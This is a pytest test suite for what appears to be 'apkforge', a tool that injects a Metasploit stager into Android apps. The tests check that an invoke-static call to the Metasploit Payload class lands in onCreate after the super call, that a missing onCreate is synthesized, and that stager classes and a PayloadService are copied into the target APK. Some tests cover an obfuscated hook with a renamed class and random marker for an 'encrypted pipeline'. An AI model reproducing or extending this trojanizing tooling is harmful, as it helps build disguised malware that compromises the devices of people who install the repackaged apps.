"""Smali hook injection.

The insertion point is the part that breaks real builds: an instruction
placed above `.registers` produces a file apktool refuses to assemble, and a
second `invoke-static` in a re-forged APK starts the payload twice.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from apkforge import smali
from apkforge.errors import BuildError

ACTIVITY = """\
.class public Lcom/example/app/MainActivity;
.super Landroid/app/Activity;
.source "MainActivity.java"


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    return-void
.end method


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .locals 1

    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    const/4 v0, 0x1

    return-void
.end method
"""

NO_ONCREATE = """\
.class public Lcom/example/app/Game;
.super Landroid/app/Activity;
.source "Game.java"


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    return-void
.end method
"""

LOCALS_ONCREATE = """\
.class public Lcom/example/app/Legacy;
.super Landroid/support/v7/app/AppCompatActivity;
.source "Legacy.java"


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .locals 2

    const/4 v0, 0x0

    return-void
.end method
"""

LEGACY_HOOKED = """\
.class public Lcom/example/app/Old;
.super Landroid/app/Activity;
.source "Old.java"


# virtual methods
.method protected onCreate(Landroid/os/Bundle;)V
    .locals 1

    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V

    return-void
.end method
"""


def _write(tmp_path: Path, text: str, name: str = "MainActivity.smali") -> Path:
    path = tmp_path / name
    path.write_text(text, encoding="utf-8")
    return path


def test_hook_goes_after_the_super_call(tmp_path: Path) -> None:
    path = _write(tmp_path, ACTIVITY)
    assert smali.inject_hook(path) is True
    lines = path.read_text(encoding="utf-8").splitlines()
    super_index = next(
        i for i, line in enumerate(lines) if "invoke-super" in line
    )
    hook_index = next(i for i, line in enumerate(lines) if smali.HOOK_LINE.strip() in line)
    assert hook_index == super_index + 2  # marker line, then the call
    assert lines[super_index + 1] == smali.HOOK_MARKER


def test_hook_is_not_duplicated(tmp_path: Path) -> None:
    path = _write(tmp_path, ACTIVITY)
    assert smali.inject_hook(path) is True
    assert smali.inject_hook(path) is False
    assert path.read_text(encoding="utf-8").count("invoke-static") == 1


def test_missing_oncreate_is_synthesized(tmp_path: Path) -> None:
    path = _write(tmp_path, NO_ONCREATE)
    assert smali.inject_hook(path) is True
    text = path.read_text(encoding="utf-8")
    assert ".method protected onCreate(Landroid/os/Bundle;)V" in text
    assert "invoke-super {p0, p1}, Landroid/app/Activity;->onCreate" in text
    assert smali.HOOK_LINE.strip() in text
    # Directives must precede instructions inside the synthesized method.
    block = text.split(".method protected onCreate", 1)[1]
    assert block.index(".registers 2") < block.index("invoke-super")
    assert block.index(".prologue") < block.index("invoke-super")
    assert block.count(".end method") >= 1


def test_synthesized_oncreate_inherits_the_real_superclass(tmp_path: Path) -> None:
    path = _write(tmp_path, NO_ONCREATE.replace(
        "Landroid/app/Activity;", "Landroidx/appcompat/app/AppCompatActivity;"
    ))
    smali.inject_hook(path)
    text = path.read_text(encoding="utf-8")
    assert "Landroidx/appcompat/app/AppCompatActivity;->onCreate" in text


def test_hook_never_lands_before_locals(tmp_path: Path) -> None:
    """A .locals-less method still has to get the call after the directive."""
    path = _write(tmp_path, LOCALS_ONCREATE)
    smali.inject_hook(path)
    lines = path.read_text(encoding="utf-8").splitlines()
    locals_index = next(i for i, line in enumerate(lines) if ".locals" in line)
    hook_index = next(i for i, line in enumerate(lines) if smali.HOOK_LINE.strip() in line)
    assert hook_index > locals_index


def test_legacy_hook_is_rewritten_not_appended(tmp_path: Path) -> None:
    path = _write(tmp_path, LEGACY_HOOKED)
    assert smali.inject_hook(path) is True
    text = path.read_text(encoding="utf-8")
    assert smali.LEGACY_HOOK_LINE.strip() not in text
    assert text.count("invoke-static") == 1
    assert smali.HOOK_LINE.strip() in text


def test_custom_hook_line_and_marker(tmp_path: Path) -> None:
    """The encrypted pipeline addresses R8's renamed class with its own marker."""
    path = _write(tmp_path, ACTIVITY)
    hook = "    invoke-static {p0}, Lorg/zz9/Kq;->a(Landroid/content/Context;)V"
    marker = "# 8f2ac1d9e4b7"
    assert smali.inject_hook(path, hook_line=hook, marker=marker) is True
    text = path.read_text(encoding="utf-8")
    assert hook.strip() in text
    assert marker in text
    assert smali.HOOK_LINE.strip() not in text
    assert smali.hook_present(path, marker) is True
    assert smali.hook_present(path) is False
    assert smali.inject_hook(path, hook_line=hook, marker=marker) is False


def test_hook_present_is_false_without_a_hook(tmp_path: Path) -> None:
    path = _write(tmp_path, ACTIVITY)
    assert smali.hook_present(path) is False
    assert smali.hook_present(tmp_path / "nope.smali") is False


def test_class_lookup_walks_secondary_dex_dirs(tmp_path: Path) -> None:
    (tmp_path / "smali").mkdir()
    deep = tmp_path / "smali_classes2" / "com" / "example" / "app"
    deep.mkdir(parents=True)
    target = deep / "MainActivity.smali"
    target.write_text(ACTIVITY, encoding="utf-8")

    assert smali.find_class_file(tmp_path, "com.example.app.MainActivity") == target
    assert smali.find_class_file(tmp_path, "com.example.app.Missing") is None


def test_smali_dirs_put_primary_first(tmp_path: Path) -> None:
    (tmp_path / "smali").mkdir()
    (tmp_path / "smali_classes2").mkdir()
    (tmp_path / "res").mkdir()
    names = [p.name for p in smali.smali_dirs(tmp_path)]
    assert names == ["smali", "smali_classes2"]


def test_payload_classes_are_copied_and_service_written(tmp_path: Path) -> None:
    payload = tmp_path / "payload"
    stage_dir = payload / "smali" / "com" / "metasploit" / "stage"
    stage_dir.mkdir(parents=True)
    (stage_dir / "Payload.smali").write_text(
        ".class public Lcom/metasploit/stage/Payload;", encoding="utf-8"
    )
    target = tmp_path / "target"
    (target / "smali").mkdir(parents=True)

    copied = smali.copy_payload_classes(payload, target)
    assert (copied / "stage" / "Payload.smali").is_file()

    service = smali.write_payload_service(copied)
    text = service.read_text(encoding="utf-8")
    assert ".class public Lcom/metasploit/stage/PayloadService;" in text
    assert "Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V" in text


def test_copy_fails_loudly_without_the_stage_class(tmp_path: Path) -> None:
    payload = tmp_path / "payload"
    (payload / "smali" / "com" / "metasploit" / "stage").mkdir(parents=True)
    target = tmp_path / "target"
    (target / "smali").mkdir(parents=True)
    with pytest.raises(BuildError):
        smali.copy_payload_classes(payload, target)


def test_copy_fails_when_payload_has_no_metasploit_tree(tmp_path: Path) -> None:
    payload = tmp_path / "payload"
    (payload / "smali").mkdir(parents=True)
    target = tmp_path / "target"
    (target / "smali").mkdir(parents=True)
    with pytest.raises(BuildError):
        smali.copy_payload_classes(payload, target)


def test_write_service_requires_copied_payload(tmp_path: Path) -> None:
    with pytest.raises(BuildError):
        smali.write_payload_service(tmp_path / "nothing")


def test_dex_dir_override_is_honoured(tmp_path: Path) -> None:
    payload = tmp_path / "payload"
    stage_dir = payload / "smali" / "com" / "metasploit" / "stage"
    stage_dir.mkdir(parents=True)
    (stage_dir / "Payload.smali").write_text(".class public Lx;", encoding="utf-8")
    target = tmp_path / "target"
    (target / "smali").mkdir(parents=True)
    (target / "smali_classes2").mkdir(parents=True)

    copied = smali.copy_payload_classes(payload, target, dex_dir="smali_classes2")
    assert copied == target / "smali_classes2" / "com" / "metasploit"
